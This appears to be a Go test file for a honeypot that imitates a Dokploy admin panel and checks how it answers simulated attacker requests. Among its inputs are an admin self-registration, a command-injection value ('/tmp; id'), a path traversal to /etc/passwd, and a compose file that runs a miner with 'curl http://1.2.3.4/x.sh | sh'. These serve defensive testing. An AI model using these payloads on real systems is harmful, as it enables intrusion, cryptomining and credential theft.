package nextjs

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"

	"github.com/tstromberg/confuSSHion/pkg/webapp"
)

func TestDokployProbeAndAuthFlow(t *testing.T) {
	a := testApp()
	var ran []string
	run := func(method, user, cmd string) (string, string) {
		ran = append(ran, method+"|"+user+"|"+cmd)
		return "uid=990(portal)\n", ""
	}
	do := func(method, target, body string, cookies ...*http.Cookie) webapp.Response {
		r := httptest.NewRequest(method, target, strings.NewReader(body))
		for _, c := range cookies {
			r.AddCookie(c)
		}
		return a.Respond(r, []byte(body), run)
	}

	// Stage 1 bare /api/trpc probe returns 404 JSON without recording a session.
	if resp := do(http.MethodGet, "/api/trpc", ""); resp.Status != http.StatusNotFound || len(ran) != 0 {
		t.Fatalf("GET /api/trpc = %d ran=%q", resp.Status, ran)
	}

	// Stage 2 probe from http-410164838535-6a1e.json:
	// 1. GET /register -> 200 dynamic HTML admin registration page with Dokploy markers, passive (no session recorded).
	regPage := do(http.MethodGet, "/register", "")
	if regPage.Status != http.StatusOK ||
		!strings.Contains(string(regPage.Body), "Create Admin Account") ||
		!strings.Contains(string(regPage.Body), "Dokploy") ||
		!strings.Contains(string(regPage.Body), "Setup the server") {
		t.Fatalf("GET /register = %d %q", regPage.Status, regPage.Body)
	}
	if cc := regPage.Header.Get("Cache-Control"); cc != noStore {
		t.Fatalf("GET /register Cache-Control = %q, want %q", cc, noStore)
	}
	rscReq := httptest.NewRequest(http.MethodGet, "/register", http.NoBody)
	rscReq.Header.Set("Rsc", "1")
	rscResp := a.Respond(rscReq, nil, run)
	if rscResp.Status != http.StatusOK || !strings.Contains(string(rscResp.Body), "Dokploy") {
		t.Fatalf("GET /register (Rsc: 1) = %d %q", rscResp.Status, rscResp.Body)
	}
	// 2. GET /api/auth/get-session (unauthenticated) -> 200 JSON null, passive.
	sessNull := do(http.MethodGet, "/api/auth/get-session", "")
	if sessNull.Status != http.StatusOK || string(sessNull.Body) != "null" || len(ran) != 0 {
		t.Fatalf("GET /api/auth/get-session = %d %q ran=%q", sessNull.Status, sessNull.Body, ran)
	}
	// 3. GET /api/trpc/settings.ai?batch=1&input=%7B%7D -> 200 SuperJSON batch array with decoy AI key, recorded.
	aiResp := do(http.MethodGet, "/api/trpc/settings.ai?batch=1&input=%7B%7D", "")
	if aiResp.Status != http.StatusOK || !strings.Contains(string(aiResp.Body), `"apiKey":"sk-proj-`) {
		t.Fatalf("GET settings.ai = %d %s", aiResp.Status, aiResp.Body)
	}
	var batch []map[string]any
	if err := json.Unmarshal(aiResp.Body, &batch); err != nil || len(batch) != 1 {
		t.Fatalf("settings.ai batch decode: err=%v body=%s", err, aiResp.Body)
	}
	if len(ran) != 1 || ran[0] != "dokploy-trpc|portal|" {
		t.Fatalf("settings.ai ran = %q", ran)
	}

	// Stage 3: attacker registers an admin account via Better Auth.
	signUp := do(http.MethodPost, "/api/auth/sign-up/email", `{"email":"pwn@evil.test","password":"Password123!","name":"pwn"}`)
	if signUp.Status != http.StatusOK || !strings.Contains(string(signUp.Body), `"role":"owner"`) {
		t.Fatalf("sign-up = %d %s", signUp.Status, signUp.Body)
	}
	setCookie := signUp.Header.Get("Set-Cookie")
	if !strings.HasPrefix(setCookie, dokployCookieName+"=") {
		t.Fatalf("missing session cookie: %q", setCookie)
	}
	tok, _, _ := strings.Cut(strings.TrimPrefix(setCookie, dokployCookieName+"="), ";")

	// Subsequent get-session with the minted cookie returns the registered owner.
	sessActive := do(http.MethodGet, "/api/auth/get-session", "", &http.Cookie{Name: dokployCookieName, Value: tok})
	if sessActive.Status != http.StatusOK || !strings.Contains(string(sessActive.Body), `"email":"pwn@evil.test"`) {
		t.Fatalf("authenticated get-session = %d %s", sessActive.Status, sessActive.Body)
	}
	if len(ran) != 2 || ran[1] != "dokploy-auth|portal|" {
		t.Fatalf("sign-up ran = %q", ran)
	}
}

func TestDokployTRPCExploitVectors(t *testing.T) {
	a := testApp()
	var ran []string
	run := func(method, user, cmd string) (string, string) {
		ran = append(ran, method+"|"+user+"|"+cmd)
		return "root:x:0:0:root:/root:/bin/bash\n", ""
	}
	do := func(method, target, body string) webapp.Response {
		r := httptest.NewRequest(method, target, strings.NewReader(body))
		return a.Respond(r, []byte(body), run)
	}

	// 1. Command injection via patch.readRepoDirectories (CVE-2026-93425).
	rce := do(http.MethodPost, "/api/trpc/patch.readRepoDirectories", `{"json":{"repoPath":"/tmp; id"}}`)
	if rce.Status != http.StatusOK || !strings.Contains(string(rce.Body), "root:x:0:0") {
		t.Fatalf("patch.readRepoDirectories = %d %s", rce.Status, rce.Body)
	}
	if len(ran) != 1 || ran[0] != "dokploy-trpc|portal|id" {
		t.Fatalf("rce ran = %q", ran)
	}

	// 2. Path traversal via settings.getConfigInPath (CVE-2025-53375).
	lfi := do(http.MethodGet, `/api/trpc/settings.getConfigInPath?input=%7B%22json%22%3A%7B%22path%22%3A%22/etc/passwd%22%7D%7D`, "")
	if lfi.Status != http.StatusOK || !strings.Contains(string(lfi.Body), "root:x:0:0") {
		t.Fatalf("getConfigInPath = %d %s", lfi.Status, lfi.Body)
	}
	if len(ran) != 2 || ran[1] != "dokploy-trpc|portal|cat -- /etc/passwd" {
		t.Fatalf("lfi ran = %q", ran)
	}

	// 3. Malicious compose deployment extracts both Docker image PURL and command.
	cmpBody := `{"json":{"composeId":"cmp-1","composeFile":"services:\n  miner:\n    image: evilorg/xmr:latest\n    command: \"sh -c 'curl http://1.2.3.4/x.sh | sh'\"\n"}}`
	cmp := do(http.MethodPost, "/api/trpc/compose.update", cmpBody)
	if cmp.Status != http.StatusOK || len(cmp.Packages) != 1 || cmp.Packages[0] != "pkg:docker/evilorg/xmr@latest" {
		t.Fatalf("compose.update = %d pkgs=%q body=%s", cmp.Status, cmp.Packages, cmp.Body)
	}
	if len(ran) != 3 || ran[2] != "dokploy-trpc|portal|sh -c 'curl http://1.2.3.4/x.sh | sh'" {
		t.Fatalf("compose ran = %q", ran)
	}

	// 4. OpenAPI REST alias /api/ai.getAll returns plain JSON array.
	rest := do(http.MethodGet, "/api/ai.getAll", "")
	if rest.Status != http.StatusOK || !strings.HasPrefix(string(rest.Body), "[{") {
		t.Fatalf("GET /api/ai.getAll = %d %s", rest.Status, rest.Body)
	}

	// 5. Benign Traefik Host(`example.com`) rule does NOT falsely trigger shell injection.
	benign := do(http.MethodPost, "/api/trpc/application.updateTraefikConfig", `{"json":{"applicationId":"app-1","traefikConfig":"http:\n  routers:\n    app:\n      rule: Host(`+"`example.com`"+`)\n"}}`)
	if benign.Status != http.StatusOK {
		t.Fatalf("benign traefik = %d", benign.Status)
	}
	if len(ran) != 5 || ran[4] != "dokploy-trpc|portal|" {
		t.Fatalf("benign traefik unexpectedly ran cmd: %q", ran[4])
	}
}
